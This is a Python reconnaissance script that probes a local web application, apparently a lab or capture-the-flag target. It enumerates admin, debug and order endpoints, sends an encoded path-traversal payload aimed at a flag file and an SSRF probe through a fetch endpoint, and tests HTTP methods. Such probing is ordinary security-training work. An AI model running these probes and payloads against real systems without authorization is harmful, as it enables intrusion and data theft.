import json, urllib.request, urllib.error

BASE = "http://127.0.0.1:8890"

def req(method, path, headers=None, body=None):
    url = BASE + path
    data = None
    h = dict(headers or {})
    if body is not None:
        data = json.dumps(body).encode()
        h["Content-Type"] = "application/json"
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=6) as resp:
            return resp.status, resp.read(700).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(300).decode("utf-8", "replace")
    except Exception as e:
        return None, "ERR:" + str(e)

print("HEALTH", req("GET", "/health"))
paths = ["/", "/health", "/api/openapi.json", "/admin", "/api/internal/debug",
         "/api/orders/1", "/api/orders/2", "/api/orders/3", "/api/orders/abc",
         "/api/user/profile", "/media/logo.txt", "/media/%2e%2e%2fsecret%2fflag.txt",
         "/api/fetch?url=http://127.0.0.1:8890/health", "/__level", "/api/nope"]
for p in paths:
    print("GET", p, "=>", req("GET", p))
print("---- POST (noauth empty body) ----")
for p in ["/api/login", "/api/coupon/redeem", "/api/render/run", "/api/import", "/api/render/template", "/__level"]:
    print("POST", p, "=>", req("POST", p, body={}))
print("---- method matrix ----")
for p in ["/", "/health", "/api/login", "/api/orders/1", "/admin", "/api/fetch"]:
    row = []
    for m in ["PUT", "DELETE", "PATCH", "OPTIONS", "HEAD"]:
        row.append(f"{m}={req(m, p)[0]}")
    print(p, " ".join(row))
